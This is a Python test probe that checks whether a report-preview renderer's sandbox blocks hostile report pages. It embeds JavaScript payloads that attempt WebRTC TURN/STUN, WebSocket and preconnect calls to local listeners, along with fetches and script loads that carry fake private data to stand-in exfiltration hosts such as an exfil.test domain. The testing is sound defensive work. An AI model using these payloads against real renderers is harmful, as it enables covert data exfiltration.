"""Run in the real image; listener counts never contain credentials or payloads."""

import errno
import hashlib
import json
import os
import shutil
import socket
import subprocess
import sys
import threading
import time
from contextlib import closing
from http.server import BaseHTTPRequestHandler, ThreadingHTTPServer
from pathlib import Path
from types import SimpleNamespace
from unittest.mock import patch

from metrics_book_runner.descendants import descendant_ids, stop_descendants
from metrics_book_runner.identity import child_command
from metrics_book_runner.jobs import report_previews as previews
from metrics_book_runner.protection import protect_process

protect_process()
vector = sys.argv[1]
batch = vector.startswith("batch_")
Path("/tmp/probe-vector").write_text(vector)
if vector == "fail_closed":
    code = """
from pathlib import Path
from metrics_book_runner.jobs.report_previews import render_child
try:
    render_child('http://127.0.0.1', 'synthetic-role', 'sample.html',
                 'light', Path('/opt/preview-assets'))
except ValueError as error:
    assert str(error) == 'preview_worker_identity', type(error).__name__
else:
    raise AssertionError('Linux render ran without the worker uid')
"""
    result = subprocess.run(
        child_command([sys.executable, "-I", "-c", code]), check=False
    )
    assert result.returncode == 0
    print(json.dumps({"passed": True, "vector": vector}))
    sys.exit(0)
container_ip = socket.gethostbyname(socket.gethostname())
policy = json.loads(Path("/policy.json").read_text())
hits = []
bad_requests = []
query_requests = []
listeners = []
for kind, port in (
    (socket.SOCK_STREAM, 0),
    (socket.SOCK_DGRAM, 0),
    (socket.SOCK_DGRAM, 53),
):
    listener = socket.socket(socket.AF_INET, kind)
    listener.bind(("0.0.0.0", port))
    listener.settimeout(0.1)
    if kind == socket.SOCK_STREAM:
        listener.listen()
    listeners.append(listener)

    def listen(
        server: socket.socket = listener, stream: bool = kind == socket.SOCK_STREAM
    ) -> None:
        while True:
            try:
                if stream:
                    connection, _ = server.accept()
                    hits.append("tcp")
                    connection.close()
                else:
                    server.recvfrom(65536)
                    hits.append("dns" if server.getsockname()[1] == 53 else "stun_udp")
            except TimeoutError:
                continue

    threading.Thread(target=listen, daemon=True).start()
tcp, udp, _ = [listener.getsockname()[1] for listener in listeners]
assets = Path("/opt/preview-assets")
locked = json.loads((assets / "lock.json").read_text())
script = ""
if vector == "network":
    # Based on the security review's TURN, STUN, DNS, preconnect and WS vectors.
    script = f"""
for (const url of [
 'turn:127.0.0.1:{tcp}?transport=tcp', 'stun:127.0.0.1:{udp}',
 'turn:{container_ip}:{tcp}?transport=tcp', 'stun:{container_ip}:{udp}',
 'turn:private-row.report.invalid:{tcp}?transport=tcp']) {{
 const pc=new RTCPeerConnection({{iceServers:[{{urls:url,
  username:btoa('synthetic-row'), credential:'x'}}],
  iceTransportPolicy:'relay'}});
 pc.createDataChannel('x');
 pc.createOffer().then(o=>pc.setLocalDescription(o)).catch(()=>{{}});
}}
try {{ new WebSocket('ws://127.0.0.1:{tcp}/ws'); }} catch (_) {{}}
const link=document.createElement('link');link.rel='preconnect';link.href='http://127.0.0.1:{tcp}/';document.head.append(link);
"""
body = (
    f"<!doctype html><body>Hostile report<script>{script}</script>"
    "<script>setTimeout(()=>document.body.dataset.reportSettled="
    "'passed',3000)</script>"
)
host_extra = ""
if vector == "superseded":
    host_extra = (
        "const stop=new AbortController();fetch('/api/v1/query',"
        "{method:'POST',signal:stop.signal,"
        "body:JSON.stringify({dataset:'sample',aql:'select 1'})}).catch(()=>{});"
        "setTimeout(()=>stop.abort(),50);"
    )
if vector == "host_diagnostic":
    host_extra = "const script=document.createElement('script');script.src='https://order-total-1234567-jane.exfil.test/private';document.head.append(script);"
if vector == "service_worker":
    host_extra = """navigator.serviceWorker.register(
 '/report-preview/assets/worker-12345678.js',{scope:'/report-preview/'}
).then(()=>{
 document.querySelector('iframe').contentDocument.body.dataset.reportSettled='failed'
}).catch(()=>{});"""
if vector == "diagnostic":
    host_extra = "fetch('https://blocked.invalid/PRIVATE_ROW?customer=PRIVATE_CUSTOMER').catch(()=>{});"
if vector == "redirect":
    host_extra = "fetch('/api/v1/datasets/sample').catch(()=>{});"
if vector == "post":
    host_extra = "fetch('/api/v1/me', {method:'POST'}).catch(()=>{});"
if vector == "other_methods":
    host_extra = "fetch('/api/v1/me', {method:'PUT'}).catch(()=>{});"
if vector == "methods":
    host_extra = (
        "Promise.all(['POST','PUT','PATCH','DELETE','OPTIONS','HEAD']"
        ".map(method=>fetch('/api/v1/me',{method}).catch(()=>{})));"
    )
asset_head = ""
if vector == "checksum":
    assets = Path("/tmp/assets")
    shutil.copytree("/opt/preview-assets", assets)
    (assets / locked[0]["file"]).write_text("window.tamperedAsset=true")
    asset_head = '<script src="' + locked[0]["url"] + '"></script>'


class Handler(BaseHTTPRequestHandler):
    def do_GET(self) -> None:
        self.answer()

    def do_POST(self) -> None:
        self.answer()

    def do_PUT(self) -> None:
        self.answer()

    def do_PATCH(self) -> None:
        self.answer()

    def do_DELETE(self) -> None:
        self.answer()

    def do_OPTIONS(self) -> None:
        self.answer()

    def do_HEAD(self) -> None:
        self.answer()

    def answer(self) -> None:
        path = self.path.split("?", 1)[0]
        if path == "/report-preview":
            content = (
                asset_head
                + (
                    '<iframe sandbox="allow-scripts" '
                    'src="/report-preview-frame"></iframe><script>'
                    if vector == "network"
                    else '<iframe src="/report-preview-frame"></iframe><script>'
                )
                + host_extra
                + "</script>"
            )
        elif path == "/report-preview-frame":
            content = body
        elif path.endswith("worker-12345678.js"):
            content = (
                "self.addEventListener('install',()=>self.skipWaiting());"
                "self.addEventListener('activate',"
                "e=>e.waitUntil(clients.claim()));"
            )
        elif path == "/api/v1/query" and vector == "superseded":
            query_requests.append(
                json.loads(self.rfile.read(int(self.headers["Content-Length"])))
            )
            time.sleep(0.3)
            content = '{"result_id":"00000000-0000-4000-8000-000000000001"}'
        elif path == "/api/v1/datasets/sample":
            self.send_response(302)
            self.send_header("Location", "/api/v1/me")
            self.end_headers()
            return
        else:
            bad_requests.append(
                (self.command, path, bool(self.headers.get("authorization")))
            )
            content = "forbidden probe"
        self.send_response(200)
        self.send_header(
            "Content-Type",
            "application/javascript" if path.endswith(".js") else "text/html",
        )
        if path == "/report-preview-frame" and vector == "network":
            self.send_header("Content-Security-Policy", policy)
        if path.endswith(".js"):
            self.send_header("Service-Worker-Allowed", "/")
        self.end_headers()
        if self.command != "HEAD":
            self.wfile.write(content.encode())

    def log_message(self, format: str, *args: object) -> None:
        return


server = ThreadingHTTPServer(("127.0.0.1", 0), Handler)
threading.Thread(target=server.serve_forever, daemon=True).start()
api = f"http://127.0.0.1:{server.server_port}"
step = subprocess.Popen(
    child_command(["/bin/sleep", "90"]),
    env={"PATH": os.defpath, "SOURCES__SHOP__API_KEY": "synthetic-next-step"},
    stdout=subprocess.DEVNULL,
)
Path("/tmp/targets.json").write_text(json.dumps([os.getpid(), step.pid]))
previews.TIMEOUT_SECONDS = 15
if vector in {"deadline", "stdin_deadline"}:
    previews.TIMEOUT_SECONDS = 1
elif vector == "stdout_cap":
    previews.TIMEOUT_SECONDS = 60
clock_patch = None
if vector in {"deadline", "stdin_deadline"}:
    parked = Path(
        "/tmp/render-survivor" if vector == "deadline" else "/tmp/render-stdin-parked"
    )
    clock_patch = patch.object(
        previews,
        "time",
        SimpleNamespace(
            monotonic=lambda: previews.TIMEOUT_SECONDS if parked.exists() else 0.0
        ),
    )
    clock_patch.start()
elif vector == "batch_ack_stall":
    # The real parent must acknowledge the first frame before the hostile child
    # parks. Advance only then, exercising the second target's deadline.
    clock_patch = patch.object(
        previews,
        "time",
        SimpleNamespace(
            monotonic=lambda: (
                previews.TIMEOUT_SECONDS
                if Path("/tmp/render-batch-ack").exists()
                else 0.0
            )
        ),
    )
    clock_patch.start()
rounds = 5 if vector == "lifecycle" else 1
zombie_counts = []
pids_counts = []
try:
    for _number in range(rounds):
        start = time.monotonic()
        error = None
        answers = []
        try:
            if batch:
                count = (
                    2
                    if vector in {"batch_ack_stall", "batch_malformed_after_first"}
                    else 1
                )
                with closing(
                    previews.render_batch_child(
                        api,
                        "synthetic-role-token",
                        [
                            {
                                "path": f"sample-{number}.html",
                                "theme": "light",
                                "datasets": [],
                                "kind": "report",
                            }
                            for number in range(count)
                        ],
                        assets,
                        timeout_seconds=previews.TIMEOUT_SECONDS,
                    )
                ) as results:
                    for answer in results:
                        assert isinstance(answer, bytes), answer
                        previews.decoded_png(answer)
                        answers.append(answer)
            else:
                png = previews.render_child(
                    api,
                    (
                        "synthetic-role-token" * 300000
                        if vector == "stdin_deadline"
                        else "synthetic-role-token"
                    ),
                    "sample.html",
                    "light",
                    assets,
                    datasets=("sample",) if vector == "superseded" else (),
                )
        except (ValueError, OSError) as refused:
            error = str(refused)
        elapsed = time.monotonic() - start
        if batch:
            assert error == (
                "preview_timeout"
                if vector == "batch_ack_stall"
                else "preview_render_failed"
            ), (vector, error)
            acknowledged = vector in {"batch_ack_stall", "batch_malformed_after_first"}
            assert len(answers) == int(acknowledged), (vector, len(answers))
            assert Path("/tmp/render-batch-ack").exists() is acknowledged
            observed = json.loads(
                Path("/tmp/render-batch-observation.json").read_text()
            )
            assert observed["uid"] == observed["gid"] == 1002, observed
            assert observed["groups"] == [], observed
            assert "SOURCES__SHOP__API_KEY" not in observed["names"], observed
            assert all(
                int(line.split()[1], 16) == 0 for line in observed["capabilities"]
            ), observed
            assert observed["home_mode"] == 0o700, observed
            assert not Path(observed["home"]).exists(), observed
        elif vector in {
            "png_parent",
            "checksum",
            "post_shot",
            "redirect",
            "diagnostic",
            "child_diagnostic",
            "host_diagnostic",
            "oversized_host_diagnostic",
            "methods",
            "post",
            "other_methods",
            "deadline",
            "stdin_deadline",
            "stdout_cap",
        }:
            assert error is not None, (vector, "render should refuse")
        elif vector != "identity":
            assert error is None, (vector, error)
        if vector in {"redirect", "methods", "post", "other_methods"}:
            expected = previews.safe_url(api + "/api/v1/me", api, assets)
            assert error == "preview_request_blocked: " + expected, (vector, error)
        if vector in {"deadline", "stdin_deadline"}:
            assert parked.exists(), "hostile child did not reach its blocking wait"
            assert error == "preview_timeout", error
        if vector == "stdout_cap":
            assert error == "preview_output_too_large", error
        if vector in {"diagnostic", "child_diagnostic"}:
            expected = (
                "sha256:"
                + hashlib.sha256(
                    b"https://blocked.invalid/PRIVATE_ROW?customer=PRIVATE_CUSTOMER"
                ).hexdigest()
            )
            assert error == "preview_request_blocked: " + expected, error
            assert "PRIVATE_ROW" not in error and "PRIVATE_CUSTOMER" not in error
        if vector == "host_diagnostic":
            value = "https://order-total-1234567-jane.exfil.test/private"
            assert (
                error
                == "preview_request_blocked: sha256:"
                + hashlib.sha256(value.encode()).hexdigest()
            ), error
            assert "jane" not in error and "1234567" not in error
        if vector == "oversized_host_diagnostic":
            value = "https://" + "x" * 4000000 + ".invalid/"
            assert (
                error
                == "preview_request_blocked: sha256:"
                + hashlib.sha256(value.encode()).hexdigest()
            ), len(error or "")
            assert len(error) <= 256, len(error)
        assert not bad_requests, bad_requests
        assert not hits, hits
        if vector == "superseded":
            assert query_requests == [{"dataset": "sample", "aql": "select 1"}]
        if vector == "identity":
            observed = json.loads(Path("/tmp/render-observation.json").read_text())
            assert "SOURCES__SHOP__API_KEY" not in observed["names"], observed
            assert observed["uid"] == 1002, observed
            assert observed["gid"] == 1002 and observed["groups"] == [], observed
            assert observed["denied"] == [errno.EACCES] * 9, observed
            assert all(
                int(line.split()[1], 16) == 0 for line in observed["capabilities"]
            ), observed
            assert observed["home_mode"] == 0o700, observed
            assert not Path(observed["home"]).exists(), observed
            assert error is None, (vector, error)
        if batch or vector in {"lifecycle", "deadline"}:
            pid = int(Path("/tmp/render-survivor").read_text())
            assert not Path(f"/proc/{pid}").exists(), ("survivor", pid)
            assert pid not in descendant_ids(set()), ("next-step snapshot", pid)
            zombies = [
                p
                for p in descendant_ids({step.pid})
                if Path(f"/proc/{p}/stat").read_text().split()[2] == "Z"
            ]
            zombie_counts.append(len(zombies))
            pids_counts.append(int(Path("/sys/fs/cgroup/pids.current").read_text()))
            assert not [
                p
                for p in descendant_ids({step.pid})
                if Path(f"/proc/{p}/stat").read_text().split()[2] == "Z"
            ]
    if batch or vector == "lifecycle":
        existing = descendant_ids(set())
        next_step = subprocess.Popen(
            child_command(["/bin/true"]),
            env={"PATH": os.defpath, "SOURCES__SHOP__API_KEY": "synthetic-next-step"},
        )
        next_step.wait(timeout=5)
        stop_descendants(existing, next_step.pid, True)
        assert not Path(f"/proc/{pid}").exists()
    print(
        json.dumps(
            {
                "passed": True,
                "vector": vector,
                "rounds": rounds,
                "last_render_seconds": round(elapsed, 3),
                "next_step_ran": batch or vector == "lifecycle",
                "identity": (
                    {
                        name: observed[name]
                        for name in (
                            "uid",
                            "gid",
                            "groups",
                            "denied",
                            "capabilities",
                            "home_mode",
                        )
                    }
                    if vector == "identity"
                    else None
                ),
                "listener_hits": len(hits),
                "yama_ptrace_scope_present": Path(
                    "/proc/sys/kernel/yama/ptrace_scope"
                ).exists(),
                "zombies_after_each_render": zombie_counts,
                "pids_current_after_each_render": pids_counts,
            }
        )
    )
finally:
    if clock_patch is not None:
        clock_patch.stop()
    step.kill()
    step.wait()
